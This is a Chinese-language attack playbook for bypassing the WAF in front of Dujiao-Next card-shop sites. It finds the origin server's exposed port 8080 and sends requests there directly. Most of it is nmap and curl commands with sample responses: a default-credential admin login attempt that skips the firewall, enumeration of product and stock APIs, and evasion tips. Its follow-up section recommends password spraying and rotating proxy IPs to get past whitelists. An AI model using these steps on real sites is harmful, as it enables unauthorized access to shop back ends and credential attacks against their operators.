# Dujiao-Next 源站 8080 明文裸奔 Go/Gin 后端 —— 绕过 443 nginx「网站防火墙」WAF

## 一句话
同一弱凭据验证请求：443 被 WAF 403，8080 直达应用层 401，业务 API 全量可达。
根因是部署时 Go/Gin 后端自己监听 8080 明文 HTTP，而 nginx+WAF 只挂在 443 前面，防护层与应用层不是一个入口。

## 前置条件
- 目标为 Dujiao-Next（独角数卡 Go 重写版：Go+Gin+GORM，Vue3 管理端，`/api/v1/*` 信封 `{status_code,msg,data}`）。
- 443 前置 nginx + 中文「网站防火墙」WAF（`server: nginx`，拦截页 `<title>网站防火墙</title>`）。
- 已拿到源站 IP（证书反查 / crt.sh / DNS 历史 / 同 C 段扫描任一途径）。
- 8080（或 8081/8082/8000/3000）对公网开放。
- 本机有系统代理时必须 `--noproxy`，否则流量按 URL 主机回到 CDN/反代，8080 直连请求根本发不出去。

## 复现步骤

### 0. 端口层先探
```bash
nmap -Pn -p 80,443,8080,8081,8082,8000,3000,9000 <ORIGIN_IP> --open
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' http://<ORIGIN_IP>:8080/
```

### 1. 判「8080 是应用本体」而不是又一层反代（关键判据）
```bash
curl -s -i --noproxy '*' http://<ORIGIN_IP>:8080/
```
```
HTTP/1.1 404 Not Found
Content-Type: text/plain
Access-Control-Allow-Origin: *
X-Request-Id: <uuid>

404 page not found
```
判据：**响应头里没有 `Server` / `nginx`**，正文是 Go `net/http` 默认的 `404 page not found`（text/plain），外加 Gin 中间件特征（`X-Request-Id`、CORS 全开）。

### 2. 阴性对照：同载荷走 443 必被 WAF 拦
```bash
curl -sk -X POST -H 'Host: <业务域>' -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}' \
  https://<ORIGIN_IP>/api/v1/admin/login
```
```
HTTP/2 403
server: nginx
content-type: text/html;charset=utf8

<!doctype html><title>网站防火墙</title>
```
→ 基线可信：WAF 的确对该内容做了拦截（不是端点不存在）。

### 3. 绕过：同载荷走 8080，直达应用层
```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}' \
  http://<ORIGIN_IP>:8080/api/v1/admin/login
```
```
HTTP/1.1 200 OK
X-Request-Id: d696e966-...

{"status_code":401,"msg":"用户名或密码错误","data":{"request_id":"d696e966-..."}}
```
→ 绕过成立：WAF 内容检测与 nginx 层 IP 限速被整体跳过，请求真的进了 Go 鉴权逻辑。

> 坑：Dujiao-Next 鉴权失败也回 **HTTP 200**，业务码在 body 的 `status_code`。只盯 HTTP 状态码会把 401 误读成"打通了"。

### 4. 业务面全量确认（顺手取版本与库存）
```bash
curl -s --noproxy '*' 'http://<ORIGIN_IP>:8080/api/v1/public/config' | jq '.data.app_version'
curl -s --noproxy '*' 'http://<ORIGIN_IP>:8080/api/v1/public/products?page=1&page_size=200' \
  | jq '.data | length'
curl -s --noproxy '*' 'http://<ORIGIN_IP>:8080/api/v1/public/products/<ID>' \
  | jq '.data | {auto_stock_available, fulfillment_type, name, price}'
```
结果样例：一次返回 116 个商品；单商品 `auto_stock_available=37`、`fulfillment_type=auto`（自动发货）。

### 5. 旁证：同机旁端口常并排放着收款网关
同 IP `8081/tcp` 明文 HTTP 暴露 BEpusdt（`<title>一款更好用的个人加密货币收款网关</title>`），说明这是一台"多服务裸监听"的小型发卡机，8080/8081 的防护面都只在 443 的 nginx 上。

## 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 8080 返回 nginx 404/502/403 | 8080 前面还有一层反代 | 换 8081/8082/8000/3000 继续探 |
| 8080 连不通 | 只监听内网/回环 | 放弃该端口，改从相邻端口或 Host 变体进 |
| 请求拿到 cf-ray / Cloudflare 页 | 走了系统代理或 CDN | 加 `--noproxy '*'`，核对响应头 |
| 403 但页面不是「网站防火墙」 | 打到了别的 vhost 或另一个 WAF 规则 | 8080 一般不校验 Host，去掉 Host 头再试 |
| 应用层 403/白名单 | 应用侧 IP 白名单 | 换出口 IP（代理池换节点）再打 |

## 后续利用方向
- 8080 上后台登录接口不再受 WAF 与限速约束，可正常做凭据验证/口令喷洒。
- `/api/v1/admin/**` 管理 API 全清单提取与鉴权口径判定，见知识库 Dujiao-Next 后台指纹条目。
- 公开面 `/api/v1/public/products`、`/api/v1/public/config` 零凭据可读版本、商品、精确库存与发货类型。